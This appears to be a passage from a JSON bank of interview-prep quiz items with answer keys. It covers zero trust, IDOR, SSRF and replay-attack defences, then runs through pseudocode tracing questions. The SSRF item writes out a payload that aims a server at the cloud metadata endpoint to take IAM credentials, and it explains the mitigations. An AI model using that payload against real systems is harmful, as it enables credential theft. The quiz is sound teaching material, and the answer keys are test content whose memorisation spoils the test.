    "topic": "Cyber Security",
    "subtopic": "Zero Trust Architecture",
    "difficulty": "Intermediate",
    "scenario": "Traditional enterprise cybersecurity relies on perimeter defense: once an employee connects to the internal corporate network via VPN, they can freely access internal databases, file servers, and intranets without re-authenticating.",
    "question": "What is the core paradigm shift of the Zero Trust Architecture model?",
    "options": [
      {
        "id": "A",
        "text": "'Never Trust, Always Verify': Eliminate implicit trust based on network location; continuously verify identity, device posture, and context for every individual resource access request."
      },
      {
        "id": "B",
        "text": "Disable all encryption on internal networks."
      },
      {
        "id": "C",
        "text": "Block all external internet traffic permanently."
      },
      {
        "id": "D",
        "text": "Rely solely on IP address whitelisting."
      }
    ],
    "correctOption": "A",
    "explanation": "Perimeter security ('castle-and-moat') fails when an attacker breaches a single VPN credential or internal device. Zero Trust assumes the internal network is already hostile. Every single request is authenticated, authorized with least privilege, and encrypted end-to-end, regardless of network location.",
    "keyTakeaway": "Zero Trust enforces 'Never Trust, Always Verify', requiring continuous contextual authentication for all resource accesses.",
    "companies": [
      "Google (BeyondCorp)",
      "Microsoft",
      "Cloudflare",
      "Accenture"
    ],
    "tags": [
      "zero-trust",
      "least-privilege",
      "enterprise-security",
      "identity"
    ]
  },
  {
    "id": 88,
    "topic": "Cyber Security",
    "subtopic": "Broken Object Level Authorization (BOLA / IDOR)",
    "difficulty": "Beginner",
    "scenario": "A healthcare portal provides an endpoint to download lab test results: `GET /api/v1/reports?report_id=10492`.\nA patient logged in with User ID 5 discovers that by changing `report_id` to `10493` in their browser, they can view another patient's medical records.",
    "question": "What vulnerability (the #1 OWASP API Security flaw) is present, and what is the proper architectural fix?",
    "options": [
      {
        "id": "A",
        "text": "Broken Object Level Authorization (BOLA) / Insecure Direct Object Reference (IDOR); verify on the server that the authenticated user (`session.user_id`) owns the requested `report_id` before returning data."
      },
      {
        "id": "B",
        "text": "Cross-Site Scripting; sanitize the report ID."
      },
      {
        "id": "C",
        "text": "SQL Injection; add single quotes around report_id."
      },
      {
        "id": "D",
        "text": "DDoS attack; rate limit the download endpoint."
      }
    ],
    "correctOption": "A",
    "explanation": "BOLA/IDOR occurs when an application provides direct access to objects based on user-supplied input without validating authorization ownership. Checking that a user is authenticated is not enough; the server must verify that the authenticated subject has explicit permission to view the specific object identifier.",
    "keyTakeaway": "Always validate that the authenticated user has explicit ownership or authorization rights to the requested object ID.",
    "companies": [
      "Uber",
      "Amazon",
      "Deloitte",
      "IBM"
    ],
    "tags": [
      "idor",
      "bola",
      "api-security",
      "authorization"
    ]
  },
  {
    "id": 89,
    "topic": "Cyber Security",
    "subtopic": "Server-Side Request Forgery (SSRF)",
    "difficulty": "Advanced",
    "scenario": "A cloud-hosted web application allows users to import profile avatars from a URL: `POST /api/avatar?url=https://example.com/pic.png`.\nAn attacker submits `url=http://169.254.169.254/latest/meta-data/iam/security-credentials/admin-role`.",
    "question": "What attack is being attempted, and why is `169.254.169.254` a critical target in cloud environments?",
    "options": [
      {
        "id": "A",
        "text": "Server-Side Request Forgery (SSRF); the server is coerced into querying the AWS/cloud link-local Instance Metadata Service (IMDS) to steal temporary IAM security credentials assigned to the host."
      },
      {
        "id": "B",
        "text": "SQL Injection targeting the local database port."
      },
      {
        "id": "C",
        "text": "Cross-Site Scripting inside cloud metadata."
      },
      {
        "id": "D",
        "text": "DNS Poisoning targeting the gateway router."
      }
    ],
    "correctOption": "A",
    "explanation": "SSRF occurs when a server fetches a remote URL supplied by an untrusted user without validation. In cloud environments (AWS, GCP, Azure), `169.254.169.254` is the link-local metadata address that dispenses IAM role credentials. Mitigate with URL whitelisting, blocking private/link-local IP ranges, and enforcing IMDSv2 (requiring session tokens).",
    "keyTakeaway": "SSRF allows attackers to abuse server backend trust to query internal metadata APIs; protect cloud workloads with IMDSv2 and IP egress filters.",
    "companies": [
      "Capital One",
      "AWS",
      "Google",
      "Microsoft"
    ],
    "tags": [
      "ssrf",
      "imds",
      "cloud-security",
      "aws-metadata"
    ]
  },
  {
    "id": 90,
    "topic": "Cyber Security",
    "subtopic": "API Security & Replay Attacks",
    "difficulty": "Intermediate",
    "scenario": "An attacker eavesdrops on an unencrypted wireless network and captures an authenticated HTTP POST request transferring funds: `POST /api/transfer { amount: 500, to: 'friend' }`.\nThe attacker replays the exact captured raw packet 20 times, causing 20 separate deductions from the victim's bank account.",
    "question": "Which combination of mechanisms prevents this Replay Attack on REST APIs?",
    "options": [
      {
        "id": "A",
        "text": "Cryptographic Nonces (unique one-time tokens), Request Timestamps with short validity windows, and HMAC request signing over HTTPS."
      },
      {
        "id": "B",
        "text": "Using JSON instead of XML."
      },
      {
        "id": "C",
        "text": "Changing the HTTP method to PUT."
      },
      {
        "id": "D",
        "text": "Increasing the password length to 30 characters."
      }
    ],
    "correctOption": "A",
    "explanation": "A Replay Attack repeats a previously valid transmission. Defenses include: 1) Nonce (number used once): the server stores seen nonces in a temporary cache (Redis) and rejects duplicates; 2) Timestamps: reject requests older than e.g. 60 seconds; 3) HMAC signatures: verify payload integrity; 4) TLS/HTTPS to prevent interception.",
    "keyTakeaway": "Defend against replay attacks using unique nonces, timestamp verification windows, and signed payloads over TLS.",
    "companies": [
      "Stripe",
      "Visa",
      "PayPal",
      "Amazon"
    ],
    "tags": [
      "replay-attack",
      "nonces",
      "hmac",
      "api-security"
    ]
  },
  {
    "id": 91,
    "topic": "Pseudocode",
    "subtopic": "Bitwise Operations",
    "difficulty": "Beginner",
    "scenario": "Integer a = 5, b = 3\nInteger c = (a & b) + (a | b)\nPrint c",
    "question": "What is the evaluated output of (a & b) + (a | b)?",
    "options": [
      {
        "id": "A",
        "text": "7"
      },
      {
        "id": "B",
        "text": "8"
      },
      {
        "id": "C",
        "text": "9"
      },
      {
        "id": "D",
        "text": "10"
      }
    ],
    "correctOption": "B",
    "explanation": "5 (101_2) & 3 (011_2) = 1. 5 | 3 = 7. 1 + 7 = 8. (a & b) + (a | b) always equals a + b.",
    "keyTakeaway": "Identity: (a & b) + (a | b) = a + b.",
    "companies": [
      "Accenture",
      "TCS",
      "Cognizant"
    ],
    "tags": [
      "pseudocode",
      "bitwise"
    ]
  },
  {
    "id": 92,
    "topic": "Pseudocode",
    "subtopic": "Bitwise XOR Swap",
    "difficulty": "Beginner",
    "scenario": "Integer p = 12, q = 7\nSet p = p ^ q\nSet q = p ^ q\nSet p = p ^ q",
    "question": "What are the values of p and q after executing the three XOR assignments?",
    "options": [
      {
        "id": "A",
        "text": "p = 12, q = 7"
      },
      {
        "id": "B",
        "text": "p = 7, q = 12"
      },
      {
        "id": "C",
        "text": "p = 0, q = 0"
      },
      {
        "id": "D",
        "text": "p = 7, q = 7"
      }
    ],
    "correctOption": "B",
    "explanation": "Three consecutive XOR assignments swap the values of two variables without a temporary variable: p becomes 7 and q becomes 12.",
    "keyTakeaway": "XOR swap algorithm swaps two variables without temporary storage.",
    "companies": [
      "Accenture",
      "IBM",
      "Capgemini"
    ],
    "tags": [
      "pseudocode",
      "xor-swap"
    ]
  },
  {
    "id": 93,
    "topic": "Pseudocode",
    "subtopic": "Bitwise Left Shift",
    "difficulty": "Beginner",
    "scenario": "Integer x = 6\nInteger y = x << 3\nPrint y",
    "question": "What is the evaluated value of 6 << 3 in decimal?",
    "options": [
      {
        "id": "A",
        "text": "18"
      },
      {
        "id": "B",
        "text": "24"
      },
      {
        "id": "C",
        "text": "48"
      },
      {
        "id": "D",
        "text": "36"
      }
    ],
    "correctOption": "C",
    "explanation": "Left shifting x << k multiplies x by 2^k. 6 * (2^3) = 6 * 8 = 48.",
    "keyTakeaway": "Left shift by k positions multiplies by 2^k.",
    "companies": [
      "Accenture",
      "CTS",
      "Infosys"
    ],
    "tags": [
      "pseudocode",
      "shift"
    ]
  },
  {
    "id": 94,
    "topic": "Pseudocode",
    "subtopic": "Bitwise Right Shift",
    "difficulty": "Beginner",
    "scenario": "Integer n = 80\nInteger ans = (n >> 2) + (n >> 4)\nPrint ans",
    "question": "What is the sum of (80 >> 2) and (80 >> 4)?",
    "options": [
      {
        "id": "A",
        "text": "25"
      },
      {
        "id": "B",
        "text": "20"
      },
      {
        "id": "C",
        "text": "15"
      },
      {
        "id": "D",
        "text": "30"
      }
    ],
    "correctOption": "A",
    "explanation": "80 >> 2 = 80 / 4 = 20. 80 >> 4 = 80 / 16 = 5. ans = 20 + 5 = 25.",
    "keyTakeaway": "Right shift by k performs integer division by 2^k.",
    "companies": [
      "Accenture",
      "TCS",
      "Wipro"
    ],
    "tags": [
      "pseudocode",
      "right-shift"
    ]
  },
  {
    "id": 95,
    "topic": "Pseudocode",
    "subtopic": "Loop Accumulator",
    "difficulty": "Intermediate",
    "scenario": "Integer sum = 0\nFor i = 1 to 5\n    If (i mod 2 != 0)\n        sum = sum + (i * 2)\n    Else\n        sum = sum - i\n    End If\nEnd For",
    "question": "What is the final accumulated value of sum after the loop finishes?",
    "options": [
      {
        "id": "A",
        "text": "12"
      },
      {
        "id": "B",
        "text": "14"
      },
      {
        "id": "C",
        "text": "16"
      },
      {
        "id": "D",
        "text": "10"
      }
    ],
    "correctOption": "A",
    "explanation": "i=1: sum=2. i=2: sum=0. i=3: sum=6. i=4: sum=2. i=5: sum=12. Final sum = 12.",
    "keyTakeaway": "Always trace accumulator changes iteration by iteration.",
    "companies": [
      "Accenture",
      "CTS",
      "Cognizant"
    ],
    "tags": [
      "pseudocode",
      "loops"
    ]
  },
  {
    "id": 96,
    "topic": "Pseudocode",
    "subtopic": "Recursion",
    "difficulty": "Intermediate",
    "scenario": "Function fun(Integer n)\n    If (n <= 1) Return 1\n    Return fun(n - 1) + 2 * fun(n - 2)\nEnd Function",
    "question": "What does the recursive call fun(4) evaluate to?",
    "options": [
      {
        "id": "A",
        "text": "9"
      },
      {
        "id": "B",
        "text": "11"
      },
      {
        "id": "C",
        "text": "15"
      },
      {
        "id": "D",
        "text": "7"
      }
    ],
    "correctOption": "B",
    "explanation": "fun(0)=1, fun(1)=1, fun(2)=3, fun(3)=5, fun(4)=11.",
    "keyTakeaway": "Build recursion results bottom-up from base cases.",
    "companies": [
      "Accenture",
      "TCS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "recursion"
    ]
  },
  {
    "id": 97,
    "topic": "Pseudocode",
    "subtopic": "Bitwise Identity",
    "difficulty": "Beginner",
    "scenario": "Integer a = 9\nInteger res = a ^ a ^ a ^ 0",
    "question": "What is the evaluated result of a ^ a ^ a ^ 0 when a = 9?",
    "options": [
      {
        "id": "A",
        "text": "0"
      },
      {
        "id": "B",
        "text": "9"
      },
      {
        "id": "C",
        "text": "18"
      },
      {
        "id": "D",
        "text": "1"
      }
    ],
    "correctOption": "B",
    "explanation": "a ^ a = 0. 0 ^ a = a. a ^ 0 = a. Thus 9 ^ 9 ^ 9 ^ 0 = 9.",
    "keyTakeaway": "Odd number of self-XOR operations evaluates to the value itself.",
    "companies": [
      "Accenture",
      "Capgemini",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "bitwise-xor"
    ]
  },
  {
    "id": 98,
    "topic": "Pseudocode",
    "subtopic": "Short-Circuit OR",
    "difficulty": "Intermediate",
    "scenario": "Integer p = 2, q = 3, r = 1\nIf ((p = p + 1) > 2 || (q = q + 1) > 3)\n    r = p + q\nEnd If",
    "question": "What values will p, q, and r hold after evaluating the conditional statement?",
    "options": [
      {
        "id": "A",
        "text": "p = 3, q = 4, r = 7"
      },
      {
        "id": "B",
        "text": "p = 3, q = 3, r = 6"
      },
      {
        "id": "C",
        "text": "p = 2, q = 3, r = 5"
      },
      {
        "id": "D",
        "text": "p = 3, q = 3, r = 1"
      }
    ],
    "correctOption": "B",
    "explanation": "p becomes 3; (3 > 2) is True. Because it is true, the || short-circuits and skips (q = q + 1). So q remains 3. r = 3 + 3 = 6.",
    "keyTakeaway": "Logical || stops evaluation once a True operand is encountered.",
    "companies": [
      "Accenture",
      "CTS",
      "Cognizant"
    ],
    "tags": [
      "pseudocode",
      "short-circuit"
    ]
  },
  {
    "id": 99,
    "topic": "Pseudocode",
    "subtopic": "Loop Skip Count",
    "difficulty": "Intermediate",
    "scenario": "Integer c = 0\nFor i = 1 to 3\n    For j = 1 to 3\n        If (i == j) Continue\n        c = c + 1\n    End For\nEnd For",
    "question": "How many times does the inner loop increment the counter c?",
    "options": [
      {
        "id": "A",
        "text": "3"
      },
      {
        "id": "B",
        "text": "6"
      },
      {
        "id": "C",
        "text": "9"
      },
      {
        "id": "D",
        "text": "0"
      }
    ],
    "correctOption": "B",
    "explanation": "Total 3 x 3 = 9 iterations. In 3 cases i == j (1,1), (2,2), (3,3), continue skips increment. Total c = 9 - 3 = 6.",
    "keyTakeaway": "Non-diagonal cells in an N x N matrix count equals N^2 - N.",
    "companies": [
      "Accenture",
      "TCS",
      "Wipro"
    ],
    "tags": [
      "pseudocode",
      "loops"
    ]
  },
  {
    "id": 100,
    "topic": "Pseudocode",
    "subtopic": "Operator Precedence",
    "difficulty": "Intermediate",
    "scenario": "Integer a = 4, b = 7\nInteger c = (a++) + (++b) + a\nPrint c",
    "question": "What is the evaluated sum of (a++) + (++b) + a when a = 4 and b = 7?",
    "options": [
      {
        "id": "A",
        "text": "19"
      },
      {
        "id": "B",
        "text": "17"
      },
      {
        "id": "C",
        "text": "18"
      },
      {
        "id": "D",
        "text": "20"
      }
    ],
    "correctOption": "B",
    "explanation": "(a++) uses 4, then a becomes 5. (++b) increments b to 8 and uses 8. Current a is 5. Total = 4 + 8 + 5 = 17.",
    "keyTakeaway": "Postfix uses original value before incrementing; prefix increments first.",
    "companies": [
      "Accenture",
      "IBM",
      "TCS"
    ],
    "tags": [
      "pseudocode",
      "increment"
    ]
  },
  {
    "id": 101,
    "topic": "Pseudocode",
    "subtopic": "Bitwise Power of 2 Test",
    "difficulty": "Intermediate",
    "scenario": "Integer x = 32\nIf ((x & (x - 1)) == 0) Print 'Yes' Else Print 'No'",
    "question": "What mathematical property does the expression (x & (x - 1)) == 0 verify for positive integers?",
    "options": [
      {
        "id": "A",
        "text": "Checks if x is odd"
      },
      {
        "id": "B",
        "text": "Checks if x is a power of 2"
      },
      {
        "id": "C",
        "text": "Checks if x is a prime"
      },
      {
        "id": "D",
        "text": "Checks if x is divisible by 3"
      }
    ],
    "correctOption": "B",
    "explanation": "Powers of 2 have only one bit set. Subtracting 1 inverts all lower bits. Their bitwise AND is 0.",
    "keyTakeaway": "(x & (x - 1)) == 0 tests whether x is a power of 2.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q101"
    ]
  },
  {
    "id": 102,
    "topic": "Pseudocode",
    "subtopic": "Sum of Digits Logic",
    "difficulty": "Beginner",
    "scenario": "Integer n = 942, s = 0\nWhile (n > 0)\n    s = s + (n mod 10)\n    n = n / 10\nEnd While",
    "question": "What is the final sum of digits s for n = 942?",
    "options": [
      {
        "id": "A",
        "text": "13"
      },
      {
        "id": "B",
        "text": "15"
      },
      {
        "id": "C",
        "text": "18"
      },
      {
        "id": "D",
        "text": "11"
      }
    ],
    "correctOption": "B",
    "explanation": "Digits are 2, 4, 9. Sum = 2 + 4 + 9 = 15.",
    "keyTakeaway": "Modulo 10 extracts the last digit; division by 10 truncates it.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q102"
    ]
  },
  {
    "id": 103,
    "topic": "Pseudocode",
    "subtopic": "Bitwise NOT Inversion",
    "difficulty": "Intermediate",
    "scenario": "Integer a = 8\nInteger b = ~a",
    "question": "In two's complement representation, what is the value of ~8?",
    "options": [
      {
        "id": "A",
        "text": "-8"
      },
      {
        "id": "B",
        "text": "-9"
      },
      {
        "id": "C",
        "text": "7"
      },
      {
        "id": "D",
        "text": "-7"
      }
    ],
    "correctOption": "B",
    "explanation": "The bitwise NOT formula is ~N = -(N + 1). Here, ~8 = -(8 + 1) = -9.",
    "keyTakeaway": "~N in signed systems equals -(N + 1).",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q103"
    ]
  },
  {
    "id": 104,
    "topic": "Pseudocode",
    "subtopic": "Recursive Power",
    "difficulty": "Beginner",
    "scenario": "Function pow(a, b)\n    If (b == 0) Return 1\n    Return a * pow(a, b - 1)\nEnd Function",
    "question": "What is the return value of pow(3, 3)?",
    "options": [
      {
        "id": "A",
        "text": "9"
      },
      {
        "id": "B",
        "text": "18"
      },
      {
        "id": "C",
        "text": "27"
      },
      {
        "id": "D",
        "text": "81"
      }
    ],
    "correctOption": "C",
    "explanation": "3^3 = 3 * 3 * 3 = 27.",
    "keyTakeaway": "Recursive exponentiation multiplies base by itself exponent times.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q104"
    ]
  },
  {
    "id": 105,
    "topic": "Pseudocode",
    "subtopic": "Count Set Bits",
    "difficulty": "Intermediate",
    "scenario": "Integer n = 13 // binary 1101\nInteger cnt = 0\nWhile (n > 0)\n    cnt = cnt + (n & 1)\n    n = n >> 1\nEnd While",
    "question": "How many set bits (1s) are counted in the binary representation of 13?",
    "options": [
      {
        "id": "A",
        "text": "2"
      },
      {
        "id": "B",
        "text": "3"
      },
      {
        "id": "C",
        "text": "4"
      },
      {
        "id": "D",
        "text": "1"
      }
    ],
    "correctOption": "B",
    "explanation": "13 in binary is 1101_2, which has three 1s. cnt = 3.",
    "keyTakeaway": "(n & 1) extracts the LSB, right shift moves to the next bit.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q105"
    ]
  },
  {
    "id": 106,
    "topic": "Pseudocode",
    "subtopic": "For Loop Step Count",
    "difficulty": "Beginner",
    "scenario": "Integer count = 0\nFor i = 2 to 22 Step 4\n    count = count + 1\nEnd For",
    "question": "How many total iterations does the loop execute from 2 to 22 with step 4?",
    "options": [
      {
        "id": "A",
        "text": "5"
      },
      {
        "id": "B",
        "text": "6"
      },
      {
        "id": "C",
        "text": "7"
      },
      {
        "id": "D",
        "text": "4"
      }
    ],
    "correctOption": "B",
    "explanation": "Values: 2, 6, 10, 14, 18, 22. Total count = 6.",
    "keyTakeaway": "Iteration count is floor((end - start)/step) + 1 = floor(20/4) + 1 = 6.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q106"
    ]
  },
  {
    "id": 107,
    "topic": "Pseudocode",
    "subtopic": "Array In-Place Reversal",
    "difficulty": "Intermediate",
    "scenario": "Array arr = [5, 10, 15, 20]\nSwap arr[0] and arr[3]\nSwap arr[1] and arr[2]",
    "question": "What is the value of arr[0] after both swaps are executed?",
    "options": [
      {
        "id": "A",
        "text": "5"
      },
      {
        "id": "B",
        "text": "10"
      },
      {
        "id": "C",
        "text": "20"
      },
      {
        "id": "D",
        "text": "15"
      }
    ],
    "correctOption": "C",
    "explanation": "Swapping index 0 and 3 moves 20 into index 0 and 5 into index 3.",
    "keyTakeaway": "Array reversal places the last element into the first position.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q107"
    ]
  },
  {
    "id": 108,
    "topic": "Pseudocode",
    "subtopic": "Nested Branching",
    "difficulty": "Beginner",
    "scenario": "Integer x = 50, y = 20\nIf (x > 30)\n    If (y > 25) x = x + 10 Else y = y + 10\nEnd If",
    "question": "What is the final value of y after executing the nested condition?",
    "options": [
      {
        "id": "A",
        "text": "20"
      },
      {
        "id": "B",
        "text": "30"
      },
      {
        "id": "C",
        "text": "25"
      },
      {
        "id": "D",
        "text": "35"
      }
    ],
    "correctOption": "B",
    "explanation": "x > 30 is true (50 > 30). y > 25 is false (20 > 25 is false). Else runs: y = 20 + 10 = 30.",
    "keyTakeaway": "Trace false branches in nested if-else structures.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q108"
    ]
  },
  {
    "id": 109,
    "topic": "Pseudocode",
    "subtopic": "Hexadecimal Masking",
    "difficulty": "Intermediate",
    "scenario": "Integer val = 0x3F // binary 00111111\nInteger res = val & 0x0F",
    "question": "What decimal value is produced by masking 0x3F with 0x0F?",
    "options": [
      {
        "id": "A",
        "text": "15"
      },
      {
        "id": "B",
        "text": "63"
      },
      {
        "id": "C",
        "text": "3"
      },
      {
        "id": "D",
        "text": "0"
      }
    ],
    "correctOption": "A",
    "explanation": "0x0F keeps the lower 4 bits (1111_2), which is 15 in decimal.",
    "keyTakeaway": "Masking with 0x0F extracts the lowest 4 bits (nibble).",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q109"
    ]
  },
  {
    "id": 110,
    "topic": "Pseudocode",
    "subtopic": "Factorial Loop",
    "difficulty": "Beginner",
    "scenario": "Integer fact = 1\nFor k = 1 to 4\n    fact = fact * k\nEnd For",
    "question": "What is the final value of fact representing 4!?",
    "options": [
      {
        "id": "A",
        "text": "12"
      },
      {
        "id": "B",
        "text": "24"
      },
      {
        "id": "C",
        "text": "16"
      },
      {
        "id": "D",
        "text": "8"
      }
    ],
    "correctOption": "B",
    "explanation": "1 * 2 * 3 * 4 = 24. 4! = 24.",
    "keyTakeaway": "Factorial accumulates products of consecutive integers.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q110"
    ]
  },
  {
    "id": 111,
    "topic": "Pseudocode",
    "subtopic": "Bitwise XOR with Zero",
    "difficulty": "Intermediate",
    "scenario": "Integer val = 42\nInteger out = val ^ 0",
    "question": "What is the result of evaluating 42 ^ 0?",
    "options": [
      {
        "id": "A",
        "text": "0"
      },
      {
        "id": "B",
        "text": "42"
      },
      {
        "id": "C",
        "text": "1"
      },
      {
        "id": "D",
        "text": "-42"
      }
    ],
    "correctOption": "B",
    "explanation": "Any integer XORed with zero yields the integer itself: x ^ 0 = x.",
    "keyTakeaway": "XOR identity: x ^ 0 = x.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q111"
    ]
  },
  {
    "id": 112,
    "topic": "Pseudocode",
    "subtopic": "Ternary Max Selection",
    "difficulty": "Beginner",
    "scenario": "Integer m = 18, n = 25\nInteger ans = (m > n) ? m : n",
    "question": "What value is assigned to ans by the ternary conditional?",
    "options": [
      {
        "id": "A",
        "text": "18"
      },
      {
        "id": "B",
        "text": "25"
      },
      {
        "id": "C",
        "text": "43"
      },
      {
        "id": "D",
        "text": "7"
      }
    ],
    "correctOption": "B",
    "explanation": "m > n is 18 > 25 (False). The false branch evaluates to n = 25.",
    "keyTakeaway": "Ternary operator returns the second operand when condition is false.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q112"
    ]
  },
  {
    "id": 113,
    "topic": "Pseudocode",
    "subtopic": "Modulus Calculation",
    "difficulty": "Intermediate",
    "scenario": "Integer num = 79\nInteger remainder = num mod 7",
    "question": "What is the remainder when 79 is divided by 7?",
    "options": [
      {
        "id": "A",
        "text": "1"
      },
      {
        "id": "B",
        "text": "2"
      },
      {
        "id": "C",
        "text": "3"
      },
      {
        "id": "D",
        "text": "5"
      }
    ],
    "correctOption": "B",
    "explanation": "79 = 7 * 11 + 2. Remainder is 2.",
    "keyTakeaway": "Modulo arithmetic computes the remainder.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q113"
    ]
  },
  {
    "id": 114,
    "topic": "Pseudocode",
    "subtopic": "While Loop Halving",
    "difficulty": "Beginner",
    "scenario": "Integer cnt = 0, n = 64\nWhile (n > 1)\n    n = n / 2\n    cnt = cnt + 1\nEnd While",
    "question": "How many division steps does it take for 64 to reach 1?",
    "options": [
      {
        "id": "A",
        "text": "5"
      },
      {
        "id": "B",
        "text": "6"
      },
      {
        "id": "C",
        "text": "7"
      },
      {
        "id": "D",
        "text": "8"
      }
    ],
    "correctOption": "B",
    "explanation": "64 -> 32 -> 16 -> 8 -> 4 -> 2 -> 1 (6 divisions, log2(64) = 6).",
    "keyTakeaway": "Repeated halving takes log2(N) steps.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q114"
    ]
  },
  {
    "id": 115,
    "topic": "Pseudocode",
    "subtopic": "Division by Zero Guard",
    "difficulty": "Intermediate",
    "scenario": "Integer divisor = 0, dividend = 100\nIf (divisor != 0 && dividend / divisor > 1) Print 'Valid' Else Print 'Safe'",
    "question": "Why does the statement execute safely and print 'Safe'?",
    "options": [
      {
        "id": "A",
        "text": "Because the compiler ignores division by zero"
      },
      {
        "id": "B",
        "text": "Because logical AND short-circuits when the first condition is false"
      },
      {
        "id": "C",
        "text": "Because division by zero returns infinity"
      },
      {
        "id": "D",
        "text": "Because integer division truncates errors"
      }
    ],
    "correctOption": "B",
    "explanation": "divisor != 0 is False. Logical AND terminates immediately without evaluating dividend / divisor.",
    "keyTakeaway": "Short-circuiting in && prevents fatal runtime exceptions.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q115"
    ]
  },
  {
    "id": 116,
    "topic": "Pseudocode",
    "subtopic": "Bitwise AND of Odd Number",
    "difficulty": "Beginner",
    "scenario": "Integer val = 37\nInteger check = val & 1",
    "question": "What does val & 1 evaluate to for any positive odd integer?",
    "options": [
      {
        "id": "A",
        "text": "0"
      },
      {
        "id": "B",
        "text": "1"
      },
      {
        "id": "C",
        "text": "val"
      },
      {
        "id": "D",
        "text": "2"
      }
    ],
    "correctOption": "B",
    "explanation": "Every odd integer has its least significant bit set to 1. 37 & 1 = 1.",
    "keyTakeaway": "x & 1 == 1 tests if an integer is odd.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q116"
    ]
  },
  {
    "id": 117,
    "topic": "Pseudocode",
    "subtopic": "Bitwise AND of Even Number",
    "difficulty": "Intermediate",
    "scenario": "Integer val = 48\nInteger check = val & 1",
    "question": "What does val & 1 evaluate to for any positive even integer?",
    "options": [
      {
        "id": "A",
        "text": "0"
      },
      {
        "id": "B",
        "text": "1"
      },
      {
        "id": "C",
        "text": "48"
      },
      {
        "id": "D",
        "text": "-1"
      }
    ],
    "correctOption": "A",
    "explanation": "Every even integer has its least significant bit set to 0. 48 & 1 = 0.",
    "keyTakeaway": "x & 1 == 0 tests if an integer is even.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q117"
    ]
  },
  {
    "id": 118,
    "topic": "Pseudocode",
    "subtopic": "String Length Output",
    "difficulty": "Beginner",
    "scenario": "String str = 'Accenture'\nInteger len = length(str)",
    "question": "What is the character length of the string 'Accenture'?",
    "options": [
      {
        "id": "A",
        "text": "8"
      },
      {
        "id": "B",
        "text": "9"
      },
      {
        "id": "C",
        "text": "10"
      },
      {
        "id": "D",
        "text": "7"
      }
    ],
    "correctOption": "B",
    "explanation": "Characters: A-c-c-e-n-t-u-r-e = 9 letters.",
    "keyTakeaway": "Count total characters in the string.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q118"
    ]
  },
  {
    "id": 119,
    "topic": "Pseudocode",
    "subtopic": "Array Boundary Index",
    "difficulty": "Intermediate",
    "scenario": "Array arr[5] = [1, 2, 3, 4, 5]",
    "question": "In zero-based indexing, what is the valid index of the last element in an array of size 5?",
    "options": [
      {
        "id": "A",
        "text": "4"
      },
      {
        "id": "B",
        "text": "5"
      },
      {
        "id": "C",
        "text": "6"
      },
      {
        "id": "D",
        "text": "3"
      }
    ],
    "correctOption": "A",
    "explanation": "In 0-based indexing, array of size N has indices 0 to N-1 (here 0 to 4).",
    "keyTakeaway": "Last element in zero-based indexing is at index N-1.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q119"
    ]
  },
  {
    "id": 120,
    "topic": "Pseudocode",
    "subtopic": "Logical NOT Inversion",
    "difficulty": "Beginner",
    "scenario": "Boolean flag = False\nflag = !flag\nflag = !flag",
    "question": "What is the final value of flag after two successive NOT operations?",
    "options": [
      {
        "id": "A",
        "text": "True"
      },
      {
        "id": "B",
        "text": "False"
      },
      {
        "id": "C",
        "text": "Null"
      },
      {
        "id": "D",
        "text": "1"
      }
    ],
    "correctOption": "B",
    "explanation": "!False = True, then !True = False. Two negations cancel out.",
    "keyTakeaway": "Double logical NOT !!x returns x.",
    "companies": [
      "Accenture",
      "TCS",
      "CTS",
      "IBM"
    ],
    "tags": [
      "pseudocode",
      "accenture",
      "bitwise",
      "q120"
    ]
  },
  {
    "id": 121,
    "topic": "Pseudocode",
    "subtopic": "Bitwise Left Shift by One",
    "difficulty": "Intermediate",
    "scenario": "Integer val = 17\nInteger doubled = val << 1",
    "question": "What is the numerical result of 17 << 1?",
